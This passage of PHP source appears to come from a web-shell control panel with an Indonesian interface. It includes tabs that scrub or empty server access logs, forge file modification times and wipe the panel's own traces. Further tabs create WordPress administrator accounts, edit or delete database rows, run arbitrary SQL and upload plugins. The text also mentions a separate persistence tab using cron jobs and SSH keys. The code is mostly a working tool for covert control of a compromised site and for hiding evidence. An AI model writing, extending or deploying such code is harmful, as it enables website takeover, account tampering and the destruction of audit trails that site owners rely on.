                <td><input type="checkbox" class="log-pick" name="log_files[]" value="<?php echo h($lr['p']); ?>" form="logsBulkForm" onclick="logsBulkCount()"></td>
                <td style="word-break:break-all;font-family:Consolas,monospace;font-size:11px;"><?php echo h($lr['p']); ?></td>
                <td style="white-space:nowrap;"><?php echo h(format_size($lr['s'])); ?></td>
                <td style="white-space:nowrap;font-size:11px;"><?php echo h(date('Y-m-d H:i', $lr['m'])); ?></td>
                <td><?php echo $lr['w'] ? '<span style="color:#7ee787;">w</span>' : '<span style="color:#ff7b72;">ro</span>'; ?></td>
                <td class="quick" style="white-space:nowrap;">
                    <a class="btn" href="?tab=logs&tail=<?php echo urlencode($lr['p']); ?>&path=<?php echo urlencode($cwd_real); ?>">Tail</a>
                    <a class="btn" href="?tab=logs&log=<?php echo urlencode($lr['p']); ?>&path=<?php echo urlencode($cwd_real); ?>">Scrub</a>
                    <form method="post" style="display:inline;"><input type="hidden" name="logs_action" value="truncate"><input type="hidden" name="log_file" value="<?php echo h($lr['p']); ?>"><input type="submit" class="btn btn-red" value="Kosongkan" onclick="return confirm('Kosongkan file ini? Backup .rct_bak dibuat.');"></form>
                </td>
            </tr>
        <?php endforeach; ?>
        </tbody>
    </table>
    <script>
    (function(){
        function logPicks(){ return document.querySelectorAll('input[name="log_files[]"]:checked'); }
        function logBoxes(){ return document.querySelectorAll('input[name="log_files[]"]'); }
        window.logsBulkCount = function(){
            var n = logPicks().length, el = document.getElementById('logSelCount');
            if (el) el.textContent = n + ' dipilih';
            var all = document.getElementById('logSelAll');
            if (all) all.checked = logBoxes().length > 0 && n === logBoxes().length;
            return n;
        };
        window.logsBulkToggleAll = function(cb){
            var b = logBoxes(); for (var i = 0; i < b.length; i++) b[i].checked = cb.checked; logsBulkCount();
        };
        window.logsBulkSubmit = function(op){
            var n = logsBulkCount();
            if (!n) { alert('Pilih minimal satu file log dulu.'); return; }
            if (op === 'scrub') {
                var p = document.getElementById('logBulkPat');
                if (!p || !p.value.trim()) { alert('Isi pattern scrub dulu.'); return; }
                if (!confirm('Scrub ' + n + ' file log terpilih? Backup .rct_bak dibuat.')) return;
            } else {
                if (!confirm('Kosongkan ' + n + ' file log terpilih? Backup .rct_bak dibuat.')) return;
            }
            document.getElementById('logBulkOp').value = op;
            document.getElementById('logsBulkForm').submit();
        };
    })();
    </script>
    <?php else: ?>
    <div class="muted">Nggak nemu log di path umum (open_basedir / permission / lokasi custom) — isi path manual di form bawah.</div>
    <?php endif; ?>
</div>

<form method="post" class="box">
    <div class="name">Scrub log</div>
    <div class="muted" style="margin-bottom:8px;font-size:11px;">Hapus semua baris yang mengandung salah satu pattern (pisah koma atau newline, case-insensitive). File bakal ditulis ulang penuh.</div>
    <input type="text" name="log_file" value="<?php echo h($lg_pre); ?>" placeholder="/var/log/apache2/access.log" style="width:100%;font-size:11px;margin-bottom:6px;">
    <textarea name="log_pattern" rows="3" style="width:100%;font-size:11px;font-family:Consolas,monospace;"><?php echo h($lg_defpat); ?></textarea>
    <div style="display:flex; gap:8px; flex-wrap:wrap; margin-top:8px; align-items:center;">
        <input type="submit" name="logs_action" value="scrub" class="btn btn-green" onclick="return confirm('Scrub file log ini? Backup .rct_bak dibuat.');">
        <span class="muted" style="font-size:11px;">mtime:</span>
        <input type="text" name="log_time" placeholder="2026-11-01 03:14:00" style="width:170px;font-size:11px;">
        <input type="submit" name="logs_action" value="mtime" class="btn btn-yellow" formnovalidate>
    </div>
</form>

<div class="box">
    <div class="name">Jejak Panel</div>
    <div class="muted" style="margin-bottom:8px;font-size:11px;">Hapus file state, semua backup, dan sisa <code>.rct_*</code> di direktori panel. Cron watchdog &amp; SSH key dicabut dari tab Persistence.</div>
    <form method="post"><input type="hidden" name="logs_action" value="clean_rct"><input type="submit" class="btn btn-red" value="Bersihin jejak panel" onclick="return confirm('Hapus state + backup + sisa .rct_* ?');"></form>
</div>
<?php endif; ?>
<?php if ($tab === 'wpud'): ?>
<?php
$wpud_roles = wpsx_wp_roles();
$wpud_users = array('ok' => false, 'users' => array(), 'admins' => array(), 'roles' => array(), 'err' => '');
if ($wpsx_root !== '' && $wpsx_db['ok']) $wpud_users = wpsx_wp_users($wpsx_db, $wpsx_prefix);
$wpud_tables = array(); $wpud_tbl_err = '';
if ($wpsx_root !== '' && $wpsx_db['ok']) {
    $tr = wpsx_db_select($wpsx_db, 'SHOW TABLES');
    if ($tr['ok']) {
        foreach ($tr['rows'] as $trow) { $tv = array_values($trow); if (isset($tv[0]) && $tv[0] !== '') $wpud_tables[] = (string)$tv[0]; }
    } else { $wpud_tbl_err = $tr['err']; }
}
$wpud_tbl = isset($_GET['wptable']) ? (string)$_GET['wptable'] : '';
$wpud_page = isset($_GET['wp_page']) ? max(1, (int)$_GET['wp_page']) : 1;
$wpud_tbl_rows = null; $wpud_tbl_total = 0; $wpud_tbl_err2 = '';
if ($wpsx_root !== '' && $wpsx_db['ok'] && $wpud_tbl !== '' && in_array($wpud_tbl, $wpud_tables, true)) {
    $off = ($wpud_page - 1) * 100;
    $cnt = wpsx_db_select($wpsx_db, 'SELECT COUNT(*) AS c FROM `' . $wpud_tbl . '`');
    if ($cnt['ok'] && !empty($cnt['rows'])) $wpud_tbl_total = (int)$cnt['rows'][0]['c'];
    $rr = wpsx_db_select($wpsx_db, 'SELECT * FROM `' . $wpud_tbl . '` LIMIT 100 OFFSET ' . $off);
    if ($rr['ok']) $wpud_tbl_rows = $rr['rows'];
    else $wpud_tbl_err2 = $rr['err'];
}
$wpud_tbl_cols = ($wpud_tbl !== '' && $wpsx_root !== '' && $wpsx_db['ok']) ? wpsx_db_columns($wpsx_db, $wpud_tbl) : array('ok' => false, 'cols' => array(), 'pk' => array(), 'err' => '');
$wpud_pk = ($wpud_tbl_cols['ok'] && count($wpud_tbl_cols['pk']) === 1) ? (string)$wpud_tbl_cols['pk'][0] : '';
$wpud_colinfo = array();
if ($wpud_tbl_cols['ok']) { foreach ($wpud_tbl_cols['cols'] as $cc) $wpud_colinfo[(string)$cc['Field']] = $cc; }
$wpud_edit_key = isset($_GET['edit_row']) ? (string)$_GET['edit_row'] : '';
$wpud_edit_row = null; $wpud_edit_err = '';
if ($wpud_edit_key !== '' && $wpud_tbl !== '' && $wpud_tbl_cols['ok']) {
    if ($wpud_pk === '') { $wpud_edit_err = 'Tabel ini tidak punya primary key tunggal; edit baris butuh satu kolom PRI.'; }
    else {
        $er = wpsx_db_select($wpsx_db, "SELECT * FROM `$wpud_tbl` WHERE `$wpud_pk`='" . wpsx_db_esc($wpsx_db, $wpud_edit_key) . "' LIMIT 1");
        if ($er['ok'] && !empty($er['rows'])) $wpud_edit_row = $er['rows'][0];
        elseif (!$er['ok']) $wpud_edit_err = $er['err'];
        else $wpud_edit_err = 'Baris dengan ' . $wpud_pk . '=' . $wpud_edit_key . ' tidak ditemukan.';
    }
}
$wpud_tbl_link = '?tab=wpud&path=' . urlencode($cwd_real) . '&wproot=' . urlencode($wpsx_root) . '&wptable=';
?>
<div class="box">
    <div class="name">WordPress Users &amp; Database</div>
    <form method="get" style="margin:8px 0 12px 0; display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
        <input type="hidden" name="tab" value="wpud">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <span class="muted">WP root:</span>
        <input type="text" name="wproot" value="<?php echo h($wpsx_root !== '' ? $wpsx_root : (isset($_GET['wproot']) ? $_GET['wproot'] : '')); ?>" placeholder="auto-detect dari path sekarang" style="width:340px;font-size:11px;font-family:Consolas,monospace;">
        <input type="submit" class="btn" value="Scan">
    </form>
    <?php if ($wpsx_db_msg !== ''): ?>
        <div class="msg" style="color:<?php echo $wpsx_db_ok ? '#7ee787' : '#ff9da7'; ?>;margin-bottom:10px;"><?php echo h($wpsx_db_msg); ?></div>
    <?php endif; ?>
    <?php if ($wpsx_root === ''): ?>
        <div class="muted">WordPress tidak terdeteksi dari <code><?php echo h($cwd_real); ?></code>. Isi path WP root di atas.</div>
    <?php else: ?>
        <div class="muted" style="margin-bottom:12px;font-size:11px;">
            Root: <code><?php echo h($wpsx_root); ?></code> &middot; prefix: <code><?php echo h($wpsx_prefix); ?></code> &middot;
            DB: <?php echo $wpsx_db['ok'] ? '<span style="color:#7ee787;">' . h($wpsx_db['kind']) . ' ok</span>' : '<span style="color:#ff7b72;">' . h($wpsx_db['err']) . '</span>'; ?>
        </div>
        <?php if (!$wpsx_db['ok']): ?>
            <div class="muted">Fitur user &amp; query butuh koneksi DB. Cek kredensial di <code>wp-config.php</code>.</div>
        <?php else: ?>

        <div style="margin-bottom:18px;">
            <div class="muted" style="margin-bottom:8px;font-weight:bold;color:#e6edf3;">Users</div>
            <form method="post" style="margin-bottom:12px;padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
                <input type="hidden" name="action" value="wp_user_add">
                <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                <span class="muted" style="font-size:11px;">Tambah user:</span>
                <input type="text" name="wp_ulogin" placeholder="login" style="width:130px;font-size:11px;">
                <input type="text" name="wp_uemail" placeholder="email" style="width:180px;font-size:11px;">
                <input type="password" name="wp_upass" placeholder="password" autocomplete="new-password" style="width:140px;font-size:11px;">
                <select name="wp_urole" style="font-size:11px;">
                    <?php foreach ($wpud_roles as $rk => $rv): ?><option value="<?php echo h($rk); ?>"<?php echo $rk === 'administrator' ? ' selected' : ''; ?>><?php echo h($rk); ?></option><?php endforeach; ?>
                </select>
                <input type="submit" class="btn btn-green" value="Tambah User" onclick="return confirm('Buat user WordPress baru?');">
            </form>
            <div style="display:none;">
                <?php foreach ($wpud_users['users'] as $wu): $wid = (int)$wu['ID']; ?>
                    <form method="post" id="wpuEdit_<?php echo $wid; ?>">
                        <input type="hidden" name="action" value="wp_user_save">
                        <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                        <input type="hidden" name="wp_uid" value="<?php echo $wid; ?>">
                    </form>
                <?php endforeach; ?>
            </div>
            <div style="overflow:auto;">
            <table>
                <thead><tr><th>ID</th><th>Login</th><th>Email</th><th>Display</th><th>Role</th><th>Password baru</th><th>Aksi</th></tr></thead>
                <tbody>
                <?php if (!$wpud_users['ok']): ?>
                    <tr><td colspan="7" class="muted">Gagal baca users: <?php echo h($wpud_users['err']); ?></td></tr>
                <?php elseif (empty($wpud_users['users'])): ?>
                    <tr><td colspan="7" class="muted">Tidak ada user di tabel <?php echo h($wpsx_prefix); ?>users.</td></tr>
                <?php else: ?>
                    <?php foreach ($wpud_users['users'] as $wu): $wid = (int)$wu['ID']; $cur_role = isset($wpud_users['roles'][$wid]) ? $wpud_users['roles'][$wid] : 'subscriber'; $fid = 'wpuEdit_' . $wid; ?>
                    <tr>
                        <td style="white-space:nowrap;">#<?php echo $wid; ?></td>
                        <td><b><?php echo h($wu['user_login']); ?></b><?php if (isset($wpud_users['admins'][$wid])): ?> <span style="color:#7ee787;font-size:10px;">admin</span><?php endif; ?></td>
                        <td><input type="text" name="wp_uemail" value="<?php echo h($wu['user_email']); ?>" form="<?php echo h($fid); ?>" style="width:180px;font-size:11px;"></td>
                        <td><input type="text" name="wp_udisplay" value="<?php echo h($wu['display_name']); ?>" form="<?php echo h($fid); ?>" style="width:130px;font-size:11px;"></td>
                        <td>
                            <select name="wp_urole" form="<?php echo h($fid); ?>" style="font-size:11px;">
                                <?php $opts = $wpud_roles; if (!isset($opts[$cur_role])) $opts[$cur_role] = 0; foreach ($opts as $rk => $rv): ?>
                                    <option value="<?php echo h($rk); ?>"<?php echo $rk === $cur_role ? ' selected' : ''; ?>><?php echo h($rk); ?></option>
                                <?php endforeach; ?>
                            </select>
                        </td>
                        <td><input type="password" name="wp_upass" placeholder="(kosong = tetap)" autocomplete="new-password" form="<?php echo h($fid); ?>" style="width:130px;font-size:11px;"></td>
                        <td class="quick" style="white-space:nowrap;">
                            <button type="submit" class="btn btn-green" form="<?php echo h($fid); ?>" onclick="return confirm('Simpan perubahan user #<?php echo $wid; ?>?');">Simpan</button>
                            <form method="post" style="display:inline;">
                                <input type="hidden" name="action" value="wp_user_delete">
                                <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                                <input type="hidden" name="wp_uid" value="<?php echo $wid; ?>">
                                <input type="submit" class="btn btn-red" value="Hapus" onclick="return confirm('Hapus user #<?php echo $wid; ?> (<?php echo h(addslashes($wu['user_login'])); ?>)? Post/komentar tidak dihapus.');">
                            </form>
                        </td>
                    </tr>
                    <?php endforeach; ?>
                <?php endif; ?>
                </tbody>
            </table>
            </div>
            <div class="muted" style="font-size:10px;margin-top:6px;">Password di-hash pakai hasher WordPress (<code>class-phpass.php</code>), fallback bcrypt kalau file tidak ada. Ganti role menulis <code><?php echo h($wpsx_prefix); ?>capabilities</code> &amp; <code>user_level</code>.</div>
        </div>

        <div style="margin-bottom:18px;">
            <div class="muted" style="margin-bottom:8px;font-weight:bold;color:#e6edf3;">Database</div>
            <?php if ($wpud_tbl_err !== ''): ?>
                <div class="muted" style="color:#ff9da7;">Gagal list tabel: <?php echo h($wpud_tbl_err); ?></div>
            <?php else: ?>
                <div style="display:flex;flex-wrap:wrap;gap:5px;margin-bottom:10px;max-height:140px;overflow:auto;padding:6px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
                    <span class="muted" style="width:100%;font-size:10px;">Klik tabel untuk browse (<?php echo count($wpud_tables); ?> tabel):</span>
                    <?php foreach ($wpud_tables as $tname): ?>
                        <a class="btn" style="padding:2px 6px;font-size:10px;<?php echo $tname === $wpud_tbl ? 'background:#1f6feb;border-color:#388bfd;' : ''; ?>" href="<?php echo h($wpud_tbl_link . urlencode($tname)); ?>"><?php echo h($tname); ?></a>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>
            <?php if ($wpud_tbl !== '' && $wpud_tbl_err2 !== ''): ?>
                <div class="muted" style="color:#ff9da7;margin-bottom:8px;">Gagal browse <code><?php echo h($wpud_tbl); ?></code>: <?php echo h($wpud_tbl_err2); ?></div>
            <?php endif; ?>
            <?php if ($wpud_tbl !== '' && $wpud_edit_key !== ''): ?>
                <div style="margin-bottom:12px;padding:10px;background:#0f1117;border:1px solid #388bfd;border-radius:6px;">
                    <div class="muted" style="margin-bottom:8px;font-weight:bold;color:#e6edf3;">Edit baris &middot; <code><?php echo h($wpud_tbl); ?></code><?php if ($wpud_pk !== ''): ?> &middot; <?php echo h($wpud_pk); ?>=<code><?php echo h($wpud_edit_key); ?></code><?php endif; ?></div>
                    <?php if ($wpud_edit_err !== ''): ?>
                        <div class="muted" style="color:#ff9da7;margin-bottom:8px;"><?php echo h($wpud_edit_err); ?></div>
                    <?php elseif ($wpud_edit_row !== null): ?>
                        <form method="post">
                            <input type="hidden" name="action" value="wp_db_row_save">
                            <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                            <input type="hidden" name="wp_table" value="<?php echo h($wpud_tbl); ?>">
                            <input type="hidden" name="wp_pk_col" value="<?php echo h($wpud_pk); ?>">
                            <input type="hidden" name="wp_pk_val" value="<?php echo h($wpud_edit_key); ?>">
                            <div style="overflow:auto;">
                            <table>
                                <thead><tr><th>Kolom</th><th>Tipe</th><th>NULL</th><th>Value</th></tr></thead>
                                <tbody>
                                <?php foreach ($wpud_colinfo as $cn => $ci): $cur = array_key_exists($cn, $wpud_edit_row) ? $wpud_edit_row[$cn] : null; $isNull = ($cur === null); $isPk = ($cn === $wpud_pk); $isAuto = (stripos(isset($ci['Extra']) ? (string)$ci['Extra'] : '', 'auto_increment') !== false); ?>
                                    <tr>
                                        <td><code><?php echo h($cn); ?></code><?php if ($isPk): ?> <span style="color:#e3b341;font-size:10px;">PRI</span><?php endif; ?><?php if ($isAuto): ?> <span class="muted" style="font-size:10px;">auto</span><?php endif; ?></td>
                                        <td class="muted" style="font-size:10px;white-space:nowrap;"><?php echo h((string)$ci['Type']); ?></td>
                                        <td style="text-align:center;"><input type="checkbox" name="nul[<?php echo h($cn); ?>]" value="1"<?php echo $isNull ? ' checked' : ''; ?><?php echo $isPk ? ' disabled' : ''; ?>></td>
                                        <td>
                                            <?php if ($isPk): ?>
                                                <input type="text" value="<?php echo h((string)$cur); ?>" disabled style="width:100%;box-sizing:border-box;font-size:11px;opacity:.7;">
                                            <?php elseif (preg_match('/text$/i', (string)$ci['Type']) && !preg_match('/^(tiny|medium|long)?text$/i', (string)$ci['Type'])): ?>
                                                <textarea name="f[<?php echo h($cn); ?>]" rows="3" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;"><?php echo h($isNull ? '' : (string)$cur); ?></textarea>
                                            <?php else: ?>
                                                <input type="text" name="f[<?php echo h($cn); ?>]" value="<?php echo h($isNull ? '' : (string)$cur); ?>" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                                            <?php endif; ?>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                                </tbody>
                            </table>
                            </div>
                            <div style="margin-top:8px;display:flex;gap:6px;align-items:center;">
                                <input type="submit" class="btn btn-green" value="Simpan Perubahan" onclick="return confirm('Update baris ini di <?php echo h(addslashes($wpud_tbl)); ?>?');">
                                <a class="btn" href="<?php echo h($wpud_tbl_link . urlencode($wpud_tbl) . '&wp_page=' . $wpud_page); ?>">Batal</a>
                                <span class="muted" style="font-size:10px;">Centang NULL = kolom diisi NULL (abaikan value). Kolom PRI tidak diubah.</span>
                            </div>
                        </form>
                    <?php endif; ?>
                </div>
            <?php endif; ?>
            <?php if ($wpud_tbl !== '' && $wpud_tbl_rows !== null): ?>
                <div style="margin-bottom:12px;">
                    <div class="muted" style="margin-bottom:6px;font-size:11px;">Tabel <code><?php echo h($wpud_tbl); ?></code> &middot; total <b style="color:#7ee787;"><?php echo $wpud_tbl_total; ?></b> baris &middot; halaman <?php echo $wpud_page; ?> (100/hal)<?php if ($wpud_pk === ''): ?> &middot; <span style="color:#e3b341;">tanpa PK tunggal: edit/hapus baris nonaktif</span><?php endif; ?></div>
                    <div style="overflow:auto;">
                    <table>
                        <thead><tr><th>Aksi</th><?php foreach ($wpud_colinfo as $cn => $ci): ?><th><?php echo h($cn); ?></th><?php endforeach; ?></tr></thead>
                        <tbody>
                        <?php if (empty($wpud_tbl_rows)): ?>
                            <tr><td colspan="<?php echo count($wpud_colinfo) + 1; ?>" class="muted">Tabel kosong.</td></tr>
                        <?php else: ?>
                            <?php foreach ($wpud_tbl_rows as $row): ?>
                            <tr>
                                <td class="quick" style="white-space:nowrap;">
                                    <?php if ($wpud_pk !== '' && array_key_exists($wpud_pk, $row)): $pkv = (string)$row[$wpud_pk]; ?>
                                        <a class="btn" style="padding:2px 6px;font-size:10px;" href="<?php echo h($wpud_tbl_link . urlencode($wpud_tbl) . '&wp_page=' . $wpud_page . '&edit_row=' . urlencode($pkv)); ?>">Edit</a>
                                        <form method="post" style="display:inline;">
                                            <input type="hidden" name="action" value="wp_db_row_delete">
                                            <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                                            <input type="hidden" name="wp_table" value="<?php echo h($wpud_tbl); ?>">
                                            <input type="hidden" name="wp_pk_col" value="<?php echo h($wpud_pk); ?>">
                                            <input type="hidden" name="wp_pk_val" value="<?php echo h($pkv); ?>">
                                            <input type="submit" class="btn btn-red" style="padding:2px 6px;font-size:10px;" value="Hapus" onclick="return confirm('Hapus baris <?php echo h(addslashes($wpud_pk)); ?>=<?php echo h(addslashes($pkv)); ?> dari <?php echo h(addslashes($wpud_tbl)); ?>?');">
                                        </form>
                                    <?php else: ?>
                                        <span class="muted">-</span>
                                    <?php endif; ?>
                                </td>
                                <?php if (!empty($wpud_tbl_rows[0])): foreach (array_keys($wpud_tbl_rows[0]) as $ck): $cell = isset($row[$ck]) ? $row[$ck] : null; ?>
                                    <td style="font-family:Consolas,monospace;font-size:11px;max-width:320px;word-break:break-all;"><?php if ($cell === null): ?><span class="muted" style="font-style:italic;">NULL</span><?php else: ?><?php $cs = (string)$cell; echo h(strlen($cs) > 300 ? substr($cs, 0, 300) . '…' : $cs); ?><?php endif; ?></td>
                                <?php endforeach; endif; ?>
                            </tr>
                            <?php endforeach; ?>
                        <?php endif; ?>
                        </tbody>
                    </table>
                    </div>
                    <div style="margin-top:8px;display:flex;gap:6px;align-items:center;flex-wrap:wrap;">
                        <?php if ($wpud_page > 1): ?>
                            <a class="btn" href="<?php echo h($wpud_tbl_link . urlencode($wpud_tbl) . '&wp_page=' . ($wpud_page - 1)); ?>">&larr; Prev</a>
                        <?php endif; ?>
                        <?php if (($wpud_page * 100) < $wpud_tbl_total): ?>
                            <a class="btn" href="<?php echo h($wpud_tbl_link . urlencode($wpud_tbl) . '&wp_page=' . ($wpud_page + 1)); ?>">Next &rarr;</a>
                        <?php endif; ?>
                        <a class="btn" href="?tab=wpud&path=<?php echo urlencode($cwd_real); ?>&wproot=<?php echo urlencode($wpsx_root); ?>">Tutup browse</a>
                    </div>
                    <details style="margin-top:10px;">
                        <summary class="btn btn-green" style="display:inline-block;cursor:pointer;">+ Insert baris baru</summary>
                        <form method="post" style="margin-top:8px;padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
                            <input type="hidden" name="action" value="wp_db_row_insert">
                            <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                            <input type="hidden" name="wp_table" value="<?php echo h($wpud_tbl); ?>">
                            <div style="overflow:auto;">
                            <table>
                                <thead><tr><th>Kolom</th><th>Tipe</th><th>NULL</th><th>Value</th></tr></thead>
                                <tbody>
                                <?php foreach ($wpud_colinfo as $cn => $ci): $isAuto = (stripos(isset($ci['Extra']) ? (string)$ci['Extra'] : '', 'auto_increment') !== false); ?>
                                    <tr>
                                        <td><code><?php echo h($cn); ?></code><?php if ($isAuto): ?> <span class="muted" style="font-size:10px;">auto</span><?php endif; ?></td>
                                        <td class="muted" style="font-size:10px;white-space:nowrap;"><?php echo h((string)$ci['Type']); ?></td>
                                        <td style="text-align:center;"><input type="checkbox" name="nul[<?php echo h($cn); ?>]" value="1"></td>
                                        <td>
                                            <?php if ($isAuto): ?>
                                                <span class="muted" style="font-size:10px;">auto_increment — diisi otomatis</span>
                                            <?php else: ?>
                                                <input type="text" name="f[<?php echo h($cn); ?>]" value="<?php echo h(isset($ci['Default']) && $ci['Default'] !== null ? (string)$ci['Default'] : ''); ?>" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                                            <?php endif; ?>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                                </tbody>
                            </table>
                            </div>
                            <div style="margin-top:8px;">
                                <input type="submit" class="btn btn-green" value="Insert Baris" onclick="return confirm('Insert baris baru ke <?php echo h(addslashes($wpud_tbl)); ?>?');">
                                <span class="muted" style="font-size:10px;">Field kosong diisi string kosong; centang NULL untuk NULL.</span>
                            </div>
                        </form>
                    </details>
                </div>
            <?php endif; ?>
            <form method="post" style="padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
                <input type="hidden" name="action" value="wp_db_query">
                <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                <div class="muted" style="margin-bottom:6px;font-size:11px;">SQL Runner (SELECT/SHOW/DESCRIBE/EXPLAIN menampilkan tabel; lainnya dieksekusi):</div>
                <textarea name="wp_sql" rows="4" style="width:100%;box-sizing:border-box;background:#0d1117;color:#e6edf3;border:1px solid #30363d;padding:8px;border-radius:6px;font-family:Consolas,monospace;font-size:12px;" placeholder="SELECT ID, user_login FROM <?php echo h($wpsx_prefix); ?>users LIMIT 20;"><?php echo h($wpsx_q_sql); ?></textarea>
                <div style="margin-top:8px;">
                    <input type="submit" class="btn btn-green" value="Run Query" onclick="return confirm('Jalankan query ini ke database WordPress?');">
                </div>
            </form>
            <?php if ($wpsx_q_rows !== null): ?>
                <div style="margin-top:10px;">
                    <div class="muted" style="margin-bottom:6px;font-size:11px;">Hasil query (<?php echo count($wpsx_q_rows); ?> baris):</div>
                    <?php echo wpsx_html_table($wpsx_q_rows, 200); ?>
                </div>
            <?php endif; ?>
        </div>
        <?php endif; ?>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'wpplugins'): ?>
<?php
$wp_plugins_dir = ($wpsx_root !== '') ? $wpsx_root . DIRECTORY_SEPARATOR . 'wp-content' . DIRECTORY_SEPARATOR . 'plugins' : '';
$wp_plugins = ($wpsx_root !== '') ? wpsx_scan_plugins($wp_plugins_dir) : array();
$wp_active = array('ok' => false, 'list' => array());
if ($wpsx_root !== '' && $wpsx_db['ok']) $wp_active = wpsx_active_load($wpsx_db, $wpsx_prefix);
$wp_active_set = array();
foreach ($wp_active['list'] as $ap) { $wp_active_set[wpsx_norm_rel($ap)] = true; }
?>
<div class="box">
    <div class="name">WordPress Plugin Manager</div>
    <form method="get" style="margin:8px 0 12px 0; display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
        <input type="hidden" name="tab" value="wpplugins">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <span class="muted">WP root:</span>
        <input type="text" name="wproot" value="<?php echo h($wpsx_root !== '' ? $wpsx_root : (isset($_GET['wproot']) ? $_GET['wproot'] : '')); ?>" placeholder="auto-detect dari path sekarang" style="width:340px;font-size:11px;font-family:Consolas,monospace;">
        <input type="submit" class="btn" value="Scan">
    </form>
    <?php if ($wpsx_msg !== ''): ?>
        <div class="msg" style="color:<?php echo $wpsx_msg_ok ? '#7ee787' : '#ff9da7'; ?>;margin-bottom:10px;"><?php echo h($wpsx_msg); ?></div>
    <?php endif; ?>
    <?php if ($wpsx_root === ''): ?>
        <div class="muted">WordPress tidak terdeteksi dari <code><?php echo h($cwd_real); ?></code>. Isi path WP root di atas (folder yang ada <code>wp-config.php</code> / <code>wp-load.php</code>).</div>
    <?php else: ?>
        <div class="muted" style="margin-bottom:10px;font-size:11px;">
            Root: <code><?php echo h($wpsx_root); ?></code> &middot;
            plugins: <b style="color:#7ee787;"><?php echo count($wp_plugins); ?></b> &middot;
            aktif: <b style="color:#7ee787;"><?php echo count($wp_active['list']); ?></b> &middot;
            DB: <?php echo $wpsx_db['ok'] ? '<span style="color:#7ee787;">' . h($wpsx_db['kind']) . ' ok</span>' : '<span style="color:#ff7b72;">' . h($wpsx_db['err']) . '</span>'; ?>
        </div>
        <div class="form-grid" style="margin-bottom:14px;">
            <div>
                <div class="muted" style="margin-bottom:4px;">Upload plugin (.zip):</div>
                <form method="post" enctype="multipart/form-data" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;">
                    <input type="hidden" name="action" value="wp_plugin_upload">
                    <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                    <input type="file" name="wp_zip" accept=".zip">
                    <input type="submit" class="btn btn-green" value="Upload &amp; Ekstrak" onclick="return confirm('Extract zip ke wp-content/plugins?');">
                </form>
            </div>
            <div>
                <div class="muted" style="margin-bottom:4px;">Install dari wordpress.org (slug):</div>
                <form method="post" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;">
                    <input type="hidden" name="action" value="wp_plugin_slug">
                    <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
                    <input type="text" name="wp_slug" placeholder="mis: woocommerce" style="width:180px;font-size:11px;">
                    <input type="submit" class="btn btn-green" value="Install" onclick="return confirm('Download & extract plugin ini dari wordpress.org?');">
                </form>
            </div>
        </div>
        <form method="post" id="wpPlugForm" style="margin:0;">
            <input type="hidden" name="action" value="wp_plugin_bulk">
            <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
            <input type="hidden" name="wp_bulk_op" id="wpBulkOp" value="">
            <input type="hidden" name="wp_single" id="wpSingle" value="">
            <div style="display:flex;flex-wrap:wrap;align-items:center;gap:8px;padding:8px 10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;margin-bottom:10px;">
                <span class="muted">Aksi massal plugin:</span>
                <button type="button" class="btn btn-green" onclick="wpBulkAction('activate')">Aktifkan terpilih</button>
                <button type="button" class="btn btn-yellow" onclick="wpBulkAction('deactivate')">Nonaktifkan terpilih</button>
                <button type="button" class="btn btn-red" onclick="wpBulkAction('delete')">Hapus terpilih</button>
                <span class="muted" id="wpSelCount" style="margin-left:auto;">0 dipilih</span>
            </div>
            <table>
                <thead><tr><th style="width:30px;"><input type="checkbox" id="wpSelAll" title="Pilih semua" onclick="wpToggleAll(this)"></th><th>Plugin</th><th>Versi</th><th>Status</th><th>Aksi</th></tr></thead>
                <tbody>
                <?php foreach ($wp_plugins as $pl): $isfile = $pl['file']; $isAct = isset($wp_active_set[$isfile]); ?>
                    <tr>
                        <td><input type="checkbox" class="wp-pick" name="paths[]" value="<?php echo h($isfile); ?>" onclick="wpSelCountFn()"></td>
                        <td style="word-break:break-word;">
                            <b><?php echo h($pl['name']); ?></b>
                            <?php if (!empty($pl['version'])): ?> <span class="muted">v<?php echo h($pl['version']); ?></span><?php endif; ?>
                            <br><code style="font-size:10px;color:#8e99ab;"><?php echo h($isfile); ?></code>
                            <?php if (!empty($pl['author'])): ?><br><span class="muted" style="font-size:11px;">by <?php echo h($pl['author']); ?></span><?php endif; ?>
                            <?php if (!empty($pl['description'])): ?><br><span class="muted" style="font-size:11px;"><?php echo h($pl['description']); ?></span><?php endif; ?>
                        </td>
                        <td style="white-space:nowrap;"><?php echo h(isset($pl['version']) ? $pl['version'] : '-'); ?></td>
                        <td style="white-space:nowrap;"><?php
                            if (!$wpsx_db['ok']) echo '<span class="muted">?</span>';
                            elseif ($isAct) echo '<span style="color:#7ee787;">Aktif</span>';
                            else echo '<span style="color:#8e99ab;">Nonaktif</span>';
                        ?></td>
                        <td class="quick" style="white-space:nowrap;">
                            <?php if ($isAct): ?>
